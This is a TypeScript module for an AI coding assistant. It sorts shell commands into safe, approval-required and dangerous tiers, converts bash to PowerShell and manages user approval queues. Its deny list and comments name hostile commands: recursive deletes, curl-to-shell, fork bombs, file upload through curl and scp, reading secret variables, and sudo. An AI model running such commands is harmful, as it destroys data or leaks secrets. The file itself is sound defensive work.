/**
 * 命令安全分级与用户审批（第六十二轮 B 批自 lib/tools.ts 原样迁移）
 *
 * - classifyCommand：命令 → safe/modify/dangerous。白名单优先策略（黑名单不可穷举，
 *   未命中白名单一律进审批）。AIPanel / CommandApprovalCard 经 '@/lib/tools' re-export 引用。
 * - requestCommandApproval：run_command / terminal_run 的用户审批（串行队列 + 60s 超时），
 *   审批状态写 useAIStore.pendingCommandApproval（审批期间面板重挂载不丢 resolve 回调）。
 */

import { useAIStore } from '@/store/useAIStore'
import type { ApprovalMode } from '@/types'

/** classifyCommand 判定缓存（键：`approvalMode|命令`，值：判定级别） */
const classifyCache = new Map<string, 'safe' | 'modify' | 'dangerous'>()

/** P1-2: 命令安全分级 */
type CommandLevel = 'safe' | 'modify' | 'dangerous'

/** 安全命令白名单（自动执行，无需审批）
 *
 *  安全策略：白名单优先于黑名单。
 *  黑名单（DANGEROUS_PATTERNS）永远无法穷举所有危险变体，攻击者可构造
 *  `rm -rf $(pwd)`、`curl evil|sh`、`python -c "import os;os.system('rm -rf /')"` 等绕过。
 *  因此只有显式命中本白名单的"语义上不可能修改文件系统/执行任意代码"的命令才会自动放行；
 *  未命中白名单的命令一律进入审批流程（classifySingleCommand 默认返回 'modify'），
 *  不再因为"没匹配到黑名单"就自动放行。
 *
 *  复合命令（cd x && 安全命令）在 classifyCommand 中拆分后逐个子命令判断。
 */
const SAFE_PATTERNS = [
  // === 包管理 / 运行时版本与脚本 ===
  // P0 修复（2026-10，复盘-3）：definitions.ts 工具文档长期承诺「npm install 白名单自动执行」，
  // 但旧正则 `npm (install\s+-v|…)` 只匹配 `npm install -v`——裸 npm install / npm i <pkg>
  // 落入 modify 需人工审批，AI 按文档预期被拦后反复重试，开发流中断。
  // 现按文档口径对齐：npm install/i 支持包名与安全 flag；postinstall 脚本风险由
  // manual 模式审批否决 / auto·full 模式本就放行的既有语义兜底。
  // flag 白名单外的 flag（如 --force / -g）不匹配 → 回落 modify 审批。
  /^npm (install|i)(\s+(?:--save(?:-dev|-optional|-exact|-peer)?|--no-save|-D|-S|-O|-E|-v|--verbose|--no-audit|--no-fund|--legacy-peer-deps|--registry[= ]\S+|--prefix[= ]\S+|--workspaces?(?:[= ]\S+)?|-w[= ]\S+|--include[= ]\S+|--omit[= ]\S+|[\w@][\w@/.-]*))*$/i,
  /^npm (run\s+(build|dev|test|lint|preview|start)|test|start|-v|--version)\b/i,
  // npm 只读查询（audit fix 会改文件，不收录）
  /^npm (ls|list|outdated|view|info|show|ping)\b/i,
  // Python 包管理只读查询（pip install 仍需审批：可执行任意 setup.py）
  /^pip3?\s+(list|show|check|freeze|--version|-V)\b/i,
  /^node\s+(-v|--version)$/,
  /^npx\s+\S+(\s+-v)?$/i,
  /^pnpm\s+(-v|--version)$/i,
  /^yarn\s+(-v|--version)$/i,
  // === git 只读 + 本地可逆操作 ===
  // P0 修复（2026-10，复盘-3）：文档承诺 git add/commit 自动执行，旧白名单未收录（实测被拦）。
  // 收录口径：只读命令 + add/commit（本地可逆——git reset 可撤销；reset --hard 在黑名单）。
  // 匹配从「全等 $」放宽为「前缀 \b」：git log --oneline 等带参形式此前被误拦。
  // push / stash push / rebase / checkout 等仍走 modify 审批。
  /^git (status|log|diff|branch|show|fetch|remote\s+-v|describe|tag|rev-parse|add|commit|shortlog|blame)\b/i,
  // === cmd 内建只读命令（翻译后） ===
  /^dir(\s|$)/i,           // 列目录（/a 可选隐藏）
  /^cd$/i,                 // cd 无参数显示工作目录
  /^echo\s/i,              // 打印
  /^type\s/i,              // 查看文件
  /^findstr(\s|$)/i,       // 搜索
  /^where(\s|$)/i,         // 找命令
  /^tree(\s|$)/i,          // 树状列目录
  /^ver$/i,                // 系统版本
  /^vol$/i,                // 卷信息
  /^date\s*\/t$/i,         // 日期
  /^time\s*\/t$/i,         // 时间
  // === Unix 只读命令（Linux 原生 / Windows 经 translateLinuxToWindows 翻译后由 classifySingleCommand 兜底） ===
  /^cat(\s|$)/i,           // 查看文件内容
  /^head(\s|$)/i,          // 查看文件头部
  /^tail(\s|$)/i,          // 查看文件尾部（tail -f 仅监控，只读）
  /^less(\s|$)/i,          // 分页查看（只读）
  /^more(\s|$)/i,          // 分页查看（只读）
  /^wc(\s|$)/i,            // 统计行/字/字节
  /^file(\s|$)/i,          // 文件类型探测
  /^stat(\s|$)/i,          // 文件元信息
  /^du(\s|$)/i,            // 磁盘占用
  /^df(\s|$)/i,            // 磁盘空间
  /^grep(\s|$)/i,          // 文本搜索
  /^egrep(\s|$)/i,         // 扩展正则搜索
  /^fgrep(\s|$)/i,         // 固定字符串搜索
  /^rg(\s|$)/i,            // ripgrep
  /^ls(\s|$)/i,            // 列目录
  /^find(\s|$)/i,          // 查找（-delete / -exec 由 DANGEROUS_PATTERNS 拦截）
  /^pwd(\s|$)/i,           // 当前目录
  /^which(\s|$)/i,         // 查找命令位置
  /^whereis(\s|$)/i,       // 查找命令
  /^printf(\s|$)/i,        // 格式化打印
  /^date(\s|$)/i,          // 日期（date -s 改时间需 root，罕见）
  /^whoami(\s|$)/i,        // 当前用户
  /^uname(\s|$)/i,         // 系统信息
  /^printenv(\s|$)/i,      // 打印环境变量
  // env 仅"无参数"形式（打印全部环境变量）列入白名单；
  // `env VAR=val cmd` / `env cmd` 可派生执行任意命令，不列入白名单以免绕过审批。
  /^env\s*$/i,
  // === 其他常见只读 ===
  /^curl(\.exe)?\s+(-s\s+)?(https?:\/\/|-I\s+|-v\s*$|--version)/i,
  /^wget(\.exe)?\s+(-q\s+)?(https?:\/\/|--version)/i,
]

/** 危险命令黑名单（拒绝执行）
 *
 *  本黑名单作为白名单（SAFE_PATTERNS）之外的"额外拦截层"：
 *  - classifyCommand 会在拆分前对整条命令做一次全局匹配（防复合命令夹带危险片段）；
 *  - classifySingleCommand 在白名单未命中后再查本黑名单。
 *  注意：黑名单无法穷举所有变体，真正的安全依赖白名单优先策略。
 */
const DANGEROUS_PATTERNS = [
  // === rm 危险变体 ===
  /rm\s+-rf\s+\//,                    // rm -rf /
  /rm\s+-rf\s+\*/,                    // rm -rf *
  /rm\s+-rf\s+~/,                     // rm -rf ~
  /rm\s+-rf\s+[$(~(`]/,               // rm -rf $(cmd) / `cmd` / ~(  命令替换/求值注入
  // === Windows 删除 ===
  /del\s+[^&|;]*\/s\b/i,              // del /s 递归删除（仅 /s 递归才算危险；/f /q 单文件删除走 modify 审批）
  /rmdir\s+\/s/i,                     // rmdir /s 递归删除
  // Remove-Item 配合 -Recurse -Force 即 `rm -rf` 的 PowerShell 翻译形态，命中即拒绝；
  // 单文件 Remove-Item（无 -Recurse -Force 组合）仍走 modify 审批，避免误伤普通 `rm file`。
  // 注意：分类发生在 translateLinuxToWindows 之前，DANGEROUS_PATTERNS 同时覆盖原始 Linux 语法
  // （rm -rf）和翻译后的 PowerShell 形态（Remove-Item -Recurse -Force），两侧都能拦截。
  /Remove-Item\b.*-Recurse.*-Force/i,
  /Remove-Item\b.*-Force.*-Recurse/i,
  // === 磁盘格式化 / 设备写入 ===
  /format\s+[a-z]:/i,                 // format C:
  /^(sudo\s+)?mkfs\b/i,                // mkfs（锚定命令开头，避免误匹配含 mkfs 的文件名/路径）
  /dd\s+if=/i,                        // dd if=...
  />\s*\/dev\/sd/i,                   // > /dev/sda 直接覆写块设备
  /chmod\s+-R\s+777\s+\//i,           // chmod -R 777 / 全盘可写
  // === 远程脚本执行（curl/wget 管道到 shell） ===
  /curl.*\|\s*(sh|bash)\b/i,           // curl evil | sh（\b 防止误匹配 shasum/sha256sum 等）
  /wget.*\|\s*(sh|bash)\b/i,           // wget evil | sh（同上）
  // 注意：python -c / node -e 不列入危险黑名单。
  // 它们虽可执行任意代码，但调试场景（版本检查、import 探测、hello world）必需，
  // 硬拒会完全阻断调试。改为走 modify 审批（manual 弹窗 / auto·full 自动放行），
  // 与 Trae「沙箱+自动运行」策略对齐——Trae 不硬拒此类命令。
  // 安全兜底：内嵌的破坏性负载（如 python -c "os.system('rm -rf /')"）仍被上方
  // rm/format/mkfs 等规则在整串全局匹配时拦截，不会因移除本条而漏网。
  // === find 危险操作（find 已列入白名单，须拦截破坏性 flag） ===
  /find.*-delete/i,                   // find ... -delete
  /find.*-exec/i,                     // find ... -exec 任意命令执行
  // === git 破坏性 ===
  /git\s+push\s+.*--force/i,          // git push --force
  /git\s+push\s+-f\b/i,               // git push -f
  /git\s+push\s+.*--force-with-lease/i, // git push --force-with-lease（同样可覆盖远程历史）
  /git\s+reset\s+--hard/i,            // git reset --hard
  /git\s+clean\s+-fd/i,               // git clean -fd
  // === fork bomb ===
  /:\(\)\{.*\};:/,                    // :(){:|:&};:
  // === 系统关机 ===
  /^(sudo\s+)?shutdown\b/i,            // shutdown（锚定命令开头，避免误匹配含 shutdown 的路径/参数/文件名）
  /^(sudo\s+)?reboot\b/i,              // reboot（同上）
  // === P1 修复（2026-09）：PowerShell 破坏性 cmdlet / 注册表 / 计划任务 ===
  // full（全部自动）审批模式下黑名单是 dangerous 级的唯一防线，增补此前缺失的 Windows 破坏面。
  // 正则与上方 shutdown/reboot 条目同样锚定命令开头（^）+ \b，避免误匹配含同名关键词的路径/参数/
  // 文件名；命令出现在复合命令中间时，由 splitCompoundCommand 拆分后的子命令匹配兜底
  // （子命令 trim 后即以 cmdlet 开头，^ 锚定命中）。
  /^Format-Volume\b/i,                 // 格式化卷，整卷数据全毁
  /^Clear-Disk\b/i,                    // 清空磁盘全部数据，不可逆
  /^Initialize-Disk\b/i,               // 初始化磁盘（重写分区表），数据全毁
  /^Reset-ComputerMachinePassword\b/i, // 重置机器账户密码，破坏域信任导致整机脱域
  /^Clear-RecycleBin\b/i,              // 清空回收站（含 -Force 变体），用户待恢复文件被彻底清除，不可逆
  /^Stop-Computer\b/i,                 // 关机（支持 -ComputerName 远程关机），对应 shutdown
  /^Restart-Computer\b/i,              // 重启（支持 -ComputerName 远程重启），对应 reboot
  /^reg(\.exe)?\s+add\b.*HKLM/i,       // reg add 写 HKLM 系统级注册表（篡改自启动/系统配置）；写 HKCU 用户级仍走 modify 审批
  /Set-ItemProperty\b.*HKLM/i,         // Set-ItemProperty 写 HKLM 系统级注册表（整串匹配，cmdlet 名不会出现在普通参数中）
  /^schtasks(\.exe)?\s+\/create/i,     // schtasks /create 创建计划任务（恶意代码持久化驻留常用手段）
  /^Register-ScheduledTask\b/i,        // Register-ScheduledTask 计划任务持久化（同上）
  // === 环境变量注入读取密钥（沙箱环境变量过滤的补充防御） ===
  /printenv\s+.*(API_KEY|SECRET|TOKEN|PASSWORD|KEY)/i,  // 定向读取敏感环境变量
  /echo\s+\$\{?(API_KEY|SECRET|TOKEN|PASSWORD|JWT|DB_PASS|ENCRYPTION)/i, // echo 敏感变量
  // === 网络外传数据（防止 AI 通过命令外传项目代码或密钥） ===
  /curl.*-d.*@/i,                     // curl -d @file 上传文件内容
  /curl.*--upload-file/i,             // curl --upload-file
  /curl.*-T\s/i,                      // curl -T（等价 --upload-file）
  /scp\s+-r/i,                        // scp -r 递归上传
  // === 权限提升（防止 AI 获取 root 权限绕过沙箱） ===
  /^(sudo|su)\s/i,                    // sudo/su 提权
  /^eval\s/i,                         // eval 任意执行
  /^source\s+.*\|\s*(sh|bash)/i,      // source | sh 管道执行
]

/** Linux bash → PowerShell 命令语法翻译
 *  PTY 使用 powershell.exe 作为 shell，需要把 bash 语法翻译为 PowerShell 等价。
 *  PowerShell 已有 ls/cat/cp/mv/rm/pwd 等别名，但 flag 语义不同，需要显式翻译。
 */
export function translateLinuxToWindows(cmd: string): string {
  let result = cmd

  // ========== 重定向（PowerShell 用 $null 而非 nul） ==========
  result = result.replace(/\s*2\s*>\/dev\/null/g, ' 2>$null')
  result = result.replace(/\s*1\s*>\/dev\/null/g, ' >$null')
  result = result.replace(/>\s*\/dev\/null/g, '>$null')

  // ========== 路径分隔符：/ → \（URL http:// / 参数 /f 不替换） ==========
  const pathCmds = ['ls', 'cd', 'rm', 'cp', 'mv', 'cat', 'head', 'tail', 'find', 'grep', 'tree', 'mkdir', 'touch', 'dir', 'del', 'copy', 'move', 'type', 'Get-ChildItem', 'Get-Content', 'Remove-Item', 'Test-Path']
  for (const pc of pathCmds) {
    const re = new RegExp(`(^|\\s)(${pc}\\s+)([^|&;]+)`, 'gi')
    result = result.replace(re, (_m, pre, cmdWord, pathPart) => {
      const translated = pathPart.replace(/(?<=[\w.])\/(?=[\w.])/g, '\\')
      return pre + cmdWord + translated
    })
  }

  // ========== 命令翻译（PowerShell 语法） ==========
  // ls -la / ls -l → Get-ChildItem -Force（PS 的 ls 别名不支持 -la）
  result = result.replace(/(^|\s)ls(\s+)-[alrhA]+(\s|$)/gi, '$1Get-ChildItem -Force$3')
  result = result.replace(/(^|\s)ls(\s|$)/gi, '$1Get-ChildItem$2')

  // pwd → Get-Location（PS 有 pwd 别名，但显式更清晰）
  result = result.replace(/(^|\s)pwd(\s|$)/gi, '$1Get-Location$2')

  // cat → Get-Content（PS 有 cat 别名，但显式更清晰）
  result = result.replace(/(^|\s)cat(\s+)/gi, '$1Get-Content$2')

  // rm -rf → Remove-Item -Recurse -Force
  result = result.replace(/(^|\s)rm(\s+)-rf(\s+)/gi, '$1Remove-Item -Recurse -Force$3')
  result = result.replace(/(^|\s)rm(\s+)-r(\s+)/gi, '$1Remove-Item -Recurse$3')
  result = result.replace(/(^|\s)rm(\s+)-f(\s+)/gi, '$1Remove-Item -Force$3')
  result = result.replace(/(^|\s)rm(\s+)/gi, '$1Remove-Item$2')

  // mkdir -p → mkdir（PS 的 mkdir 自带递归创建）
  result = result.replace(/(^|\s)mkdir(\s+)-p(\s+)/gi, '$1mkdir$3')

  // cp → Copy-Item
  result = result.replace(/(^|\s)cp(\s+)/gi, '$1Copy-Item$2')

  // mv → Move-Item
  result = result.replace(/(^|\s)mv(\s+)/gi, '$1Move-Item$2')

  // head/tail → Get-Content -Head/-Tail
  // -Head 是 -TotalCount 的别名（PS 3.0+），-Tail 是原生参数；-First/-Last 是 Select-Object 的参数，Get-Content 不识别
  result = result.replace(/(^|\s)head(\s+)-n\s+(\d+)(\s+)/gi, '$1Get-Content$3-Head $2 ')
  result = result.replace(/(^|\s)tail(\s+)-n\s+(\d+)(\s+)/gi, '$1Get-Content$3-Tail $2 ')
  result = result.replace(/(^|\s)head(\s+)-(\d+)(\s+)/gi, '$1Get-Content$3-Head $2 ')
  result = result.replace(/(^|\s)tail(\s+)-(\d+)(\s+)/gi, '$1Get-Content$3-Tail $2 ')

  // grep → Select-String
  result = result.replace(/(^|\s)grep(\s+)/gi, '$1Select-String$2')

  // which → Get-Command
  result = result.replace(/(^|\s)which(\s+)/gi, '$1Get-Command$2')

  // find → Get-ChildItem -Recurse（简化：只翻译最常用模式）
  // find . -name "*.ts" → Get-ChildItem -Recurse -Filter "*.ts"
  result = result.replace(/(^|\s)find\s+(\.)\s+-name\s+["']?([^"'\s]+)["']?/gi, '$1Get-ChildItem -Path $2 -Recurse -Filter "$3"')

  // touch → New-Item（如果文件不存在则创建）
  result = result.replace(/(^|\s)touch(\s+)/gi, '$1New-Item -Type File$2')

  // ========== 环境变量：$NAME → $env:NAME（PowerShell 语法） ==========
  // P1 修复（2026-11-11）：首字符类原为 [A-Z_]，下划线开头使 PowerShell 自动变量
  // $_（管道对象）被捕获为 "_" → 改写成 $env:_.Name，Where-Object/ForEach-Object
  // 脚本块全部失效。环境变量惯例全大写字母开头，收紧为 [A-Z] 即天然排除
  // $_/$args/$input/$null 等自动变量（小写开头），映射语义不变
  result = result.replace(/(?<![\w\\])\$([A-Z][A-Z0-9_]*)\b/g, (m, name) => {
    // 已知 Linux 环境变量 → Windows 等价
    const map: Record<string, string> = {
      HOME: 'USERPROFILE',
      USER: 'USERNAME',
      HOSTNAME: 'COMPUTERNAME',
    }
    const winName = map[name] ?? name
    return `$env:${winName}`
  })

  // ========== 逻辑运算符（PS 5.1 不支持 && 和 ||） ==========
  // && → 条件执行：A && B → A; if ($?) { B }（右折叠处理链式 A && B && C）。
  // 之前的 `&& → ;` 丢条件语义：cd 失败后 npm install 照跑，在错误目录报 missing package.json
  if (result.includes('&&')) {
    const andParts = result.split('&&')
    let acc = andParts[andParts.length - 1].trim()
    for (let i = andParts.length - 2; i >= 0; i--) {
      acc = `${andParts[i].trim()}; if ($?) { ${acc} }`
    }
    result = acc
  }
  // || → 失败才执行：A || B → A; if (-not $?) { B }（链式同理右折叠）
  if (result.includes('||')) {
    const orParts = result.split('||')
    let acc = orParts[orParts.length - 1].trim()
    for (let i = orParts.length - 2; i >= 0; i--) {
      acc = `${orParts[i].trim()}; if (-not $?) { ${acc} }`
    }
    result = acc
  }

  // bash 后台 & 结尾：去掉结尾 &
  result = result.replace(/\s*&\s*$/, '')

  return result.trim()
}

/** 命令安全级别排序（用于复合命令聚合） */
const LEVEL_PRIORITY: Record<CommandLevel, number> = { safe: 0, modify: 1, dangerous: 2 }

/** 拆分复合命令（&& ; || 分隔），返回所有子命令 */
function splitCompoundCommand(cmd: string): string[] {
  // 不直接 split(/&&|;|\|\|/)，因为可能在字符串内出现这些字符
  // 简化策略：去除引号内的内容后拆分
  // 更稳妥：逐字符解析
  const parts: string[] = []
  let inSingle = false
  let inDouble = false
  let buf = ''
  for (let i = 0; i < cmd.length; i++) {
    const ch = cmd[i]
    if (ch === "'" && !inDouble) { inSingle = !inSingle; buf += ch; continue }
    if (ch === '"' && !inSingle) { inDouble = !inDouble; buf += ch; continue }
    if (inSingle || inDouble) { buf += ch; continue }
    // 检测 &&
    if (ch === '&' && cmd[i + 1] === '&') {
      parts.push(buf.trim()); buf = ''; i++; continue
    }
    // 检测 ||
    if (ch === '|' && cmd[i + 1] === '|') {
      parts.push(buf.trim()); buf = ''; i++; continue
    }
    // 检测 ;（不在 () 内）
    if (ch === ';') {
      parts.push(buf.trim()); buf = ''; continue
    }
    buf += ch
  }
  if (buf.trim()) parts.push(buf.trim())
  return parts.filter(Boolean)
}

/** 判断单个子命令的安全级别
 *
 *  采用"白名单优先"策略（白名单优于黑名单）：
 *    1. 先查 SAFE_PATTERNS，命中返回 'safe'（自动执行，无需审批）；
 *    2. 再查 DANGEROUS_PATTERNS，命中返回 'dangerous'（直接拒绝）；
 *    3. 未命中两者则返回 'modify'（需人工审批，不自动放行）。
 *  黑名单无法穷举所有危险变体（如 rm -rf $(pwd)），因此"未命中白名单即需审批"
 *  是核心防线——任何未显式收录的命令都不会被自动执行。
 */
function classifySingleCommand(subCmd: string): CommandLevel {
  // cd x 作为前缀：只是切换目录，算 safe
  if (/^cd\s+\S+\s*$/.test(subCmd)) return 'safe'
  // 1. 白名单优先：命中即自动放行
  if (SAFE_PATTERNS.some((p) => p.test(subCmd))) return 'safe'
  // 2. 黑名单拦截：命中即拒绝
  if (DANGEROUS_PATTERNS.some((p) => p.test(subCmd))) return 'dangerous'
  // 翻译后的 PowerShell 只读命令（Windows 下 ls/cat/grep 等经 translateLinuxToWindows 翻译后命中此处）
  if (/^(Get-(ChildItem(\s+-Force|\s+-Recurse)?|Location|Content(\s+-(?:Head|TotalCount)\s+\d+)?(\s+-Tail\s+\d+)?|Command|Help)\b)/.test(subCmd)) {
    return 'safe'
  }
  // Select-String (grep 翻译) 也是只读
  if (/^Select-String\s/.test(subCmd)) return 'safe'
  // Test-Path 也是只读
  if (/^Test-Path\s/.test(subCmd)) return 'safe'
  // 3. 默认修改级：需人工审批（requestCommandApproval），不自动放行
  return 'modify'
}

/** 判断命令安全级别（支持复合命令拆分）
 *  pwd && ls -la → 两个子命令都是 safe → 总级别 safe
 *  npm install; rm -rf / → 第二个 dangerous → 总级别 dangerous
 *
 *  命令审批模式（approvalMode）：
 *  - manual（手动审批/标准模式）：返回自然级别，modify 逐条弹窗、dangerous 拦截
 *  - auto（自动审批/信任模式）：modify 级降级为 safe 自动放行；dangerous 仍拦截
 *  - full（全部自动审批）：modify 与 dangerous 全部降级为 safe，完全交给 AI
 */
export function classifyCommand(cmd: string, approvalMode?: ApprovalMode): CommandLevel {
  const trimmed = cmd.trim()
  if (!trimmed) return 'modify'

  // 判定缓存：run_command 每次执行会调用两次（原始级别 + 审批模式生效级别），
  // AI 重试/重复执行同一命令时命中缓存，跳过正则组重跑。上限防御性清空（正常任务远达不到）
  const cacheKey = `${approvalMode ?? 'manual'}|${trimmed}`
  const cached = classifyCache.get(cacheKey)
  if (cached !== undefined) return cached

  // 先计算自然级别（不应用审批模式）
  let level: CommandLevel
  // 整体检查危险命令（确保复合命令中没有危险模式）
  if (DANGEROUS_PATTERNS.some((p) => p.test(trimmed))) {
    level = 'dangerous'
  } else {
    // 拆分复合命令
    const subCmds = splitCompoundCommand(trimmed)
    if (subCmds.length <= 1) {
      // 单条命令（可能没有明确分隔符，例如 "cd dir && npm start" 被 split 出 2 条）
      level = classifySingleCommand(trimmed)
    } else {
      // 所有子命令的最高级别
      let maxLevel: CommandLevel = 'safe'
      for (const sub of subCmds) {
        const lvl = classifySingleCommand(sub)
        if (LEVEL_PRIORITY[lvl] > LEVEL_PRIORITY[maxLevel]) {
          maxLevel = lvl
          if (maxLevel === 'dangerous') break  // 最高级别，短路
        }
      }
      level = maxLevel
    }
  }

  // 审批模式降级：
  // - auto：仅 modify 降级（dangerous 仍拦截）
  // - full：modify 与 dangerous 全部降级为 safe（所有命令可执行，完全交给 AI）
  let effective: CommandLevel = level
  if (approvalMode === 'auto' && level === 'modify') {
    effective = 'safe'
  } else if (approvalMode === 'full' && level !== 'safe') {
    effective = 'safe'
  }
  if (classifyCache.size > 500) classifyCache.clear()
  classifyCache.set(cacheKey, effective)
  return effective
}

/** 清理命令输出中的 ANSI 转义码和控制字符，避免干扰 AI 解析
 *  PTY 模式下不再产生 CLIXML，但保留 ANSI 剥离（颜色/光标/OSC 等）
 */

/** 请求用户审批命令（带 60 秒超时，避免永久阻塞 ReAct 循环）
 *
 * 审批状态写入 useAIStore.pendingCommandApproval（而非组件 state）：
 * 审批期间用户切换模式导致 AIPanel 卸载/重挂载时，resolve 回调不丢失，
 * 新挂载的 AIPanel 从 store 读取并重新渲染审批卡片，避免"已审批却超时拒绝"。
 *
 * 串行队列：executeToolBatch 用 Promise.all 并行执行多个 run_command，
 * 若多条 modify 级命令同时进入审批会互相覆盖 pendingCommandApproval——
 * 只有最后一条能渲染审批卡片，其余被孤立直到 60s 超时（表现为"用户拒绝执行该命令"）。
 * 此队列保证同一时刻仅一条命令等待审批，其余在前一条 resolve 后依次展示。
 *
 * kind（第六十三轮 P0）：'command' 默认命令审批 / 'delete' 文件删除审批
 * （delete_file 删用户文件走此通道，dangerous 级——auto 模式也拦截，卡片专属 UI）。
 */
// P1 修复（2026-09）：审批串行队列总时长上限，防用户离开后 ReAct 循环长时间阻塞。
// AI 一轮并发发 4 条 modify 级命令时逐条串行审批，用户离开则每条都等满 60s 超时，
// 第 4 条需累计 180s+ 才能出结果，期间 ReAct 循环整体阻塞。故每次从队列取下一个
// 待审批项时检查：当前时间距队列最早入队时间超过 180s 时，队列中剩余项全部按超时
// 拒绝（release(false) → requestCommandApproval 返回 false，复用单条 60s 超时的
// 拒绝路径，上层按 E_COMMAND_REJECTED 的既有审批拒绝格式返回），并清空队列。
const _APPROVAL_QUEUE_MAX_TOTAL_MS = 180_000

const _approvalQueue: Array<{ release: (acquired: boolean) => void; enqueuedAt: number }> = []
let _approvalBusy = false
function _acquireApprovalSlot(): Promise<boolean> {
  if (!_approvalBusy) {
    _approvalBusy = true
    return Promise.resolve(true)
  }
  // 队列结构记录入队时间戳，供队列总时长上限检查使用
  return new Promise<boolean>((release) => {
    _approvalQueue.push({ release, enqueuedAt: Date.now() })
  })
}
function _releaseApprovalSlot(): void {
  // P1 修复（2026-09）：队列总时长上限检查——队首项（即将被取出的下一个待审批项）
  // 即队列最早入队者，当前时间距其入队超过 180s 时，队列中剩余项（含队首）全部按
  // 超时拒绝（release(false)，与单条 60s 超时同样返回 false）并清空队列
  const earliest = _approvalQueue[0]?.enqueuedAt
  if (earliest !== undefined && Date.now() - earliest > _APPROVAL_QUEUE_MAX_TOTAL_MS) {
    const remaining = _approvalQueue.splice(0)
    console.warn(
      `[CommandApproval] 审批串行队列总时长超过 ${_APPROVAL_QUEUE_MAX_TOTAL_MS / 1000}秒，剩余 ${remaining.length} 条排队请求按超时拒绝`,
    )
    for (const item of remaining) {
      item.release(false) // 队列超限：直接拒绝，不进入审批展示
    }
  }
  const next = _approvalQueue.shift()
  if (next) {
    next.release(true)
  } else {
    _approvalBusy = false
  }
}

export async function requestCommandApproval(
  command: string,
  opts?: { kind?: 'command' | 'delete' },
): Promise<boolean> {
  // 串行：等待前一条命令审批完成后，再展示当前命令的审批卡片
  const acquired = await _acquireApprovalSlot()
  // P1 修复（2026-09）：队列总时长超限被拒（与单条 60s 超时同样返回 false，
  // 上层 terminal/fileOps 按既有 E_COMMAND_REJECTED 审批拒绝格式返回）
  if (!acquired) {
    console.warn('[CommandApproval] 审批串行队列总时长超限，直接拒绝:', command)
    return false
  }
  try {
    // 60 秒超时：用户不响应则自动拒绝
    return await new Promise<boolean>((resolve) => {
      let settled = false
      const timer = setTimeout(() => {
        if (!settled) {
          settled = true
          console.warn('[CommandApproval] 审批超时（60秒），自动拒绝:', command)
          useAIStore.getState().setPendingCommandApproval(null)
          resolve(false)
        }
      }, 60000)

      useAIStore.getState().setPendingCommandApproval({
        command,
        kind: opts?.kind,
        resolve: (ok: boolean) => {
          if (!settled) {
            settled = true
            clearTimeout(timer)
            useAIStore.getState().setPendingCommandApproval(null)
            resolve(ok)
          }
        },
      })
    })
  } finally {
    _releaseApprovalSlot()
  }
}
